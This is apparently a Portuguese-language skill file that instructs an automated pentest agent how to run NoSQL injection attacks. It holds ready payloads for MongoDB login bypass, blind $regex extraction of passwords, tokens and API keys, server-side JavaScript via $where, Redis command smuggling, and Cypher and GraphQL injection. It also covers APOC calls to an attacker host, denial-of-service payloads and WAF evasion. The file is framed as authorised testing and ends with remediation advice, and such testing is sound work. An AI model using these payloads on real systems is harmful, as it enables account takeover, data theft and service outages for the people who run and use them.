---
name: nosql-injection
description: Teste de injeção NoSQL cobrindo injeção de operador MongoDB, bypass de autenticação, extração cega, injeção de variável GraphQL e superfícies específicas de Redis/DynamoDB/Elasticsearch/Neo4j
license: Apache-2.0
metadata:
  author: anubis
  category: exploit
  origin: strix-agents/vulnerabilities/nosql_injection.md
---

# NoSQL Injection

> Uso autorizado apenas. Nada aqui se aplica fora do escopo/RoE carregado em
> ``anubis.guard``. Alvo fora de escopo = pare.

## Quando usar
Teste de injeção NoSQL cobrindo injeção de operador MongoDB, bypass de autenticação, extração cega, injeção de variável GraphQL e superfícies específicas de Redis/DynamoDB/Elasticsearch/Neo4j

## Pré-requisitos / escopo
- Engajamento com escopo e autorização válidos (``anubis.guard.scope``); o alvo
  precisa estar in-scope antes de qualquer comando.
- Sandbox Kali ativo; proxy de evidência de pé quando houver tráfego HTTP.
- Perfil de ruído e budget definidos (``quiet``/``balanced``/``aggressive``).

## Procedimento
Injeção NoSQL explora o descompasso entre como as aplicações passam input do usuário para as queries do banco e como o engine do banco interpreta esse input. Diferente de injeção SQL, a injeção NoSQL envolve com frequência injeção de operador (ex.: `$gt`, `$regex`, `$where` do MongoDB) ou injeção de estrutura (embutir sub-documentos JSON). A superfície é ampla: MongoDB é o alvo dominante, mas Redis, Elasticsearch, DynamoDB, Cassandra, CouchDB e Neo4j têm cada um superfícies de injeção distintas. Resolvers GraphQL que passam variáveis direto para um filtro NoSQL de backend são um vetor transversal frequente.

### Superfície de ataque

**Formatos de input que chegam aos filtros de query**
- Parâmetros de body JSON parseados direto em objetos de query
- Campos de formulário com notação de colchete (`field[$ne]=`) convertidos em objetos de operador pelo Express, PHP e middlewares parecidos
- JSON URL-encoded em query strings, headers e cookies
- Variáveis GraphQL passadas direto para filtros NoSQL no nível do resolver

**Padrões de código que habilitam injeção**
- Dicts/objetos de filtro crus vindos do input do usuário entregues a `find`/`findOne`/`aggregate`
- Concatenação de string em comandos Cypher / CQL / Redis em vez da forma parametrizada do driver
- Passthrough de ODM: Mongoose `{strict: false}`, `where()` cru do Morphia, `find()` do PyMongo com dicts JSON não sanitizados (o `eval()` legado é fatal)
- Superfícies de JavaScript server-side: `$where`, `$function`, `$accumulator`, views `_design` do CouchDB

**Stores no escopo**
MongoDB (principal), Redis, Elasticsearch, DynamoDB, Cassandra, CouchDB, Neo4j. Couchbase / DocumentDB / HBase / ScyllaDB / Memcached seguem os mesmos modelos de injeção de operador ou smuggling de comando - o DocumentDB em particular aceita payloads MongoDB sem alteração.

### Alvos de alto valor

- Endpoints de login e autenticação (campos de usuário/senha)
- APIs de busca e filtro (catálogo, busca de usuário, lookup admin)
- Fluxos de reset de senha e lookup de token
- Queries admin filtrando por role, plano ou campos de privilégio
- Endpoints que aceitam objetos JSON crus como parâmetros de query

### Reconhecimento

#### Content-Type e formato de input

- Identifique endpoints que aceitam `application/json` - estes conseguem receber objetos de operador diretamente
- Identifique endpoints que aceitam `application/x-www-form-urlencoded` - a notação de colchete `username[$ne]=x` mapeia para `{username: {$ne: 'x'}}` em muitos frameworks (Express `body-parser`, PHP)
- Determine se o backend usa Mongoose, o driver nativo do MongoDB ou um wrapper REST ODM

#### Fingerprint de erro

- Envie JSON malformado: `{"username": {"$gt": ""}}`
- Envie notação de colchete em form data: `username[$gt]=`
- Procure mensagens de erro do MongoDB: `MongoError`, `CastError`, `ValidationError`
- Stack traces revelando nomes de collection, nomes de campo, versão do driver

#### Sonda de operador

Teste se os operadores passam até o banco:
```json
{"username": {"$gt": ""}, "password": {"$gt": ""}}
```
Se a autenticação passa ou a resposta difere, a injeção de operador está confirmada.

### Vulnerabilidades-chave

#### Bypass de autenticação no MongoDB

A injeção de operador clássica contra queries de login do tipo `db.users.findOne({username: input.username, password: input.password})`:

**Injeção no body JSON:**
```json
{"username": {"$ne": null}, "password": {"$ne": null}}
```
Casa com o primeiro documento em que ambos os campos são não-nulos - normalmente o primeiro usuário/admin.

**Body de formulário (notação de colchete):**
```
username[$ne]=invalid&password[$ne]=invalid
```

**Variações:**
```json
{"username": "admin", "password": {"$gt": ""}}
{"username": {"$regex": ".*"}, "password": {"$gt": ""}}
{"username": {"$in": ["admin", "administrator", "root"]}, "password": {"$gt": ""}}
```

#### Extração cega de dados via `$regex`

Quando o resultado da query não é refletido diretamente mas é observável (resposta booleana, redirect, timing), extraia valores de campo caractere por caractere usando `$regex`:
```json
{"username": "admin", "password": {"$regex": "^a"}}
{"username": "admin", "password": {"$regex": "^b"}}
...
```
Faça busca binária no espaço de caracteres para minimizar requests. Funciona em qualquer campo string (token, código de reset, API key).

#### Injeção de JavaScript via `$where`

Se o operador `$where` está habilitado (desabilitado por default no MongoDB 7.0+; MongoDB 4.4-6.x o depreciou mas deixou `javascriptEnabled` com default `true`), injete JavaScript server-side arbitrário:
```json
{"$where": "function(){return this.role == 'admin'}"}                          // filtro direto - retorna documentos que casam
{"$where": "function(){return this.username == 'admin' && sleep(2000)}"}       // só oráculo de timing - sleep() retorna undefined (falsy), então nenhum documento é retornado; observe a latência
```
`sleep()` está disponível em MongoDB mais antigo para extração cega via diferencial de tempo de resposta.

#### `$function` e `$accumulator` (MongoDB 4.4+)

JavaScript server-side em agregações. `$function` precisa viver dentro de um contexto de expressão - `$expr`, `$project`, `$addFields`, etc. - não como filtro de topo:
```json
{"$expr": {"$function": {"body": "function(doc){return doc.role == 'admin'}", "args": ["$$ROOT"], "lang": "js"}}}
```
Limitado pelo mesmo parâmetro `javascriptEnabled` do `$where`, mas alcançável por endpoints de agregação - útil quando `$where` é filtrado na camada de query mas os pipelines de agregação continuam influenciáveis pelo usuário.

#### Injeção em pipeline de agregação

Os stages `$match`, `$lookup` e `$project` aceitam os mesmos payloads de operador que o `find()`. `$lookup.from` controlado pelo usuário é a variante de maior impacto - ela consegue pivotar a query para outra collection (ex.: de `orders` para `users`) e exfiltrar dados cross-tenant.

#### Injeção de comando no Redis

Quando comandos Redis são construídos por concatenação de string:
```python
redis.execute_command(f"SET {user_key} {value}")
```
Injete caracteres de quebra de linha (`\r\n`) para injetar comandos Redis adicionais (injeção de protocolo RESP):
```
key\r\nSET backdoor attacker_controlled\r\nSET dummy
```

#### Injeção de query string no Elasticsearch

`query_string` e `simple_query_string` aceitam sintaxe Lucene. Input do usuário fluindo direto:
```
q=normal+search            →   normal results
q=*                        →   all documents
q=role:admin               →   filter by field
q=_exists_:password_hash   →   existence probe
```

Para injeção de script Painless via `_update`:
```json
{"script": {"source": "ctx._source.role = params.r", "params": {"r": "admin"}}}
```
Se o campo `source` é controlado pelo usuário, injete Painless arbitrário.

#### Injeção de FilterExpression no DynamoDB

Injeção PartiQL permite expandir as queries previstas:
```sql
-- Previsto:
SELECT * FROM Users WHERE username = 'input'

-- Injetado:
SELECT * FROM Users WHERE username = 'x' OR '1'='1
```

#### Injeção de CQL no Cassandra

CQL tem forma de SQL, então a injeção segue o padrão SQL quando o input é concatenado em vez de bound via `session.prepare()`:

```
username: ' OR '1'='1' ALLOW FILTERING --
username: 'x' OR token(username) > token('a') ALLOW FILTERING --
```

Sem primitiva `SLEEP` ou OOB nativa - a detecção é só booleana/baseada em erro.

#### Injeção em Mango e view do CouchDB

Selectors Mango em `_find` aceitam payloads de operador no mesmo formato do MongoDB:
```json
POST /db/_find  { "selector": {"username": "admin", "password": {"$gt": ""}} }
POST /db/_find  { "selector": {"role": {"$regex": "^admin"}} }
```

Injeção em documento `_design` - se o input do usuário flui para o `views.<name>.map` de um design doc, o JavaScript roda server-side no sandbox do Couch a cada query de view:
```json
{"views": {"x": {"map": "function(doc){ emit(doc._id, doc) }"}}}
```

Sonde também `_all_docs?include_docs=true` para enumeração sem escopo e verifique configurações erradas de admin party (`_users/_all_docs` alcançável sem auth) antes do trabalho de payload.

#### Injeção de Cypher no Neo4j

Quando o input do usuário é concatenado em Cypher em vez de passado como parâmetro (`$param`):
```python
# Vulnerável
session.run(f"MATCH (u:User {{name: '{name}'}}) RETURN u")

# Injetado: name = x'}) RETURN u UNION MATCH (u:User) RETURN u //
```

**Abuso de APOC** (quando procedures `apoc.*` estão habilitadas via `dbms.security.procedures.unrestricted`):
- `CALL apoc.load.json('http://attacker/x')` - SSRF e fetch de dados externos
- `CALL apoc.cypher.run("...", {})` - execução dinâmica de query a partir de uma string
- `CALL dbms.security.listUsers()` - enumeração de usuário em Community Edition mal configurada

#### Injeção de variável GraphQL

Resolvers que passam variáveis direto para um filtro NoSQL de backend são um vetor encadeado comum:
```graphql
query Login($input: UserFilter!) {
  user(filter: $input) { id role }
}
```
Com `$input` chegando a `db.users.findOne(input)`, envie:
```json
{"input": {"username": "admin", "password": {"$ne": ""}}}
```
Use introspection (`__schema`, `__type`) para enumerar quais input types aceitam objetos arbitrários - esses são os candidatos a injeção de operador.

#### Detecção de JavaScript server-side e DoS

Faça o fingerprint do estado de SSJS antes de investir em payloads de `$where` / `$function`:
```javascript
db.adminCommand({getParameter: 1, javascriptEnabled: 1})
```

Superfície de DoS (use só com escopo de autorização explícito):
- **ReDoS**: `{"field": {"$regex": "^(a+)+$"}}` contra valores longos dispara backtracking catastrófico
- **Arrays `$in` grandes**: milhares de valores forçam varredura linear em campos sem índice
- **Loops `$where` infinitos**: `{"$where": "while(true){}"}` se SSJS está habilitado sem timeout de query
- **Agregações pesadas**: `$lookup` encadeado em collections grandes sem índice

### Técnicas de bypass

**Coerção de tipo**
- Envie operadores como arrays: `{"$gt": [""]}` - alguns drivers convertem arrays
- Misture tipos string e objeto na mesma request para disparar ramos do parser

**Encoding**
- URL-encode os colchetes: `username%5B%24ne%5D=x` → `username[$ne]=x`
- Encode duplo para WAFs na frente de backends que parseiam JSON

**Operadores alternativos**
- `$nin` (not in), `$exists: false`, `$type` - operadores alternativos que chegam ao mesmo resultado quando `$ne` é filtrado
- `$not` embrulhando outro operador: `{"field": {"$not": {"$eq": "value"}}}`
- `$expr` com `$ne` para comparações complexas: `{"$expr": {"$ne": ["$password", "wrong"]}}`

**Manipulação de estrutura**
- Chave com ponto vs objeto aninhado: `{"a.b": "c"}` vs `{"a": {"b": "c"}}` - sanitizers costumam remover uma forma mas deixar a outra passar
- Embrulho de operador em array vs objeto: alguns parsers tratam `["$or", ...]` como arrays de operador
- Prototype pollution: chaves `__proto__` e `constructor.prototype` em bodies JSON poluindo prototypes de Object consumidos downstream por query builders
- flag case-insensitive do `$regex` (`"$options": "i"`) amplia matches que filtros case-sensitive deixam passar

### Metodologia de teste

1. **Identifique endpoints que recebem query** - login, search, filter, lookup
2. **Determine o formato do input** - body JSON vs campos de formulário vs params de URL
3. **Envie payloads de sonda de erro** - objetos de operador malformados; observe erros de MongoDB/driver
4. **Tente injeção de operador** - `$ne`, `$gt`, `$regex` contra o endpoint de login
5. **Confirme o oráculo booleano** - resposta, status, redirect diferem entre predicados true/false
6. **Extraia dados às cegas** - `$regex` caractere por caractere em campos sensíveis (token, código de reset)
7. **Teste `$where`** - se detectar versão mais antiga do MongoDB, tente timing baseado em sleep de JavaScript
8. **Sonde endpoints de agregação** - injete operadores nos campos `filter`/`match`/`sort`
9. **Teste stores não-MongoDB** - `query_string` do Elasticsearch, construção de comando Redis, PartiQL do DynamoDB, selectors Mango do CouchDB, concatenação de Cypher no Neo4j, CQL do Cassandra
10. **Teste resolvers GraphQL** - envie objetos de operador via variáveis em qualquer input type que chegue a um filtro NoSQL; use introspection `__schema` para enumerar candidatos

### Validação

1. Demonstre o bypass de autenticação: envie o payload de operador, confirme que o login passa para qualquer/primeira conta
2. Extraia um secret verificável (hash de senha, reset token, API key) via extração cega com `$regex`
3. Mostre pelo menos dois payloads de operador distintos funcionando para descartar coincidência
4. Entregue antes/depois: request normal retorna 401, request injetada retorna 200
5. Para `$where`: mostre o diferencial de timing com/sem `sleep()`

### Falsos positivos

- Query builder de framework que converte o input para string antes de construir a query (Mongoose com modo `strict` ligado)
- Sanitização de input removendo chaves de operador antes de chegarem ao driver
- Endpoints que aceitam JSON mas convertem o campo `password` para string - o objeto de operador vira `[object Object]`
- Diferenças de resposta causadas por erros de validação, não por execução real do operador

### Impacto

- Bypass de autenticação concedendo acesso a contas arbitrárias ou a todas
- Extração completa de campos sensíveis (tokens, senhas hasheadas, PII) via enumeração cega por regex
- Escalação de privilégio consultando registros de admin/superuser diretamente
- Exfiltração de dados em escala via filtros `$ne`/`$regex`/`$gt` ampliados
- Execução de JavaScript server-side via `$where` em instâncias MongoDB não corrigidas

### Dicas de operador

1. Sempre tente body JSON (`{"field": {"$ne": null}}`) e formulário com notação de colchete (`field[$ne]=`) - middlewares diferentes tratam cada um de forma diferente
2. Mire campos de reset token e API key com extração `$regex`, não só senhas
3. Verifique a versão do MongoDB por mensagens de erro ou `/admin/serverStatus`; `$where` fica ativo por default em instâncias pré-7.0 - isso inclui alvos 4.4-6.x, onde `javascriptEnabled` foi depreciado mas ainda não desabilitado, mantendo-os exploráveis a menos que estejam endurecidos explicitamente
4. Para Elasticsearch, tente `_cat/indices`, `_mapping` e `_search` com `query_string: *` antes de tentar injeção de script
5. Combine o bypass de autenticação com uma segunda request para `/admin` ou `/api/users` para escalar o impacto
6. Automatize a extração `$regex` com busca binária: 7 requests por caractere contra 94 na busca linear
7. Resolvers GraphQL são um ponto de entrada pouco explorado - tente objetos de operador em qualquer input type que chegue a um filtro NoSQL e use introspection para achar campos candidatos

### Resumo

Injeção NoSQL explora a mesma causa raiz da injeção SQL - input do usuário controlando a estrutura da query - mas por embutimento de operador em vez de quebra de sintaxe. MongoDB é o alvo principal; imponha validação de schema, use equivalentes parametrizados (strict mode, schemas tipados) e nunca passe input cru do usuário como objeto de query.

## Evidência a capturar
- Requisição e resposta HTTP verbatim (par request/response do proxy),
- PoC mínimo executável e os passos exatos de reprodução,
- Resultado observado que prova o impacto (dado vazado, execução, bypass).

## Saída esperada
Findings verificados (status ``verified``/``reproducible``) com severidade, CVSS, classificação OWASP e evidência vinculada.
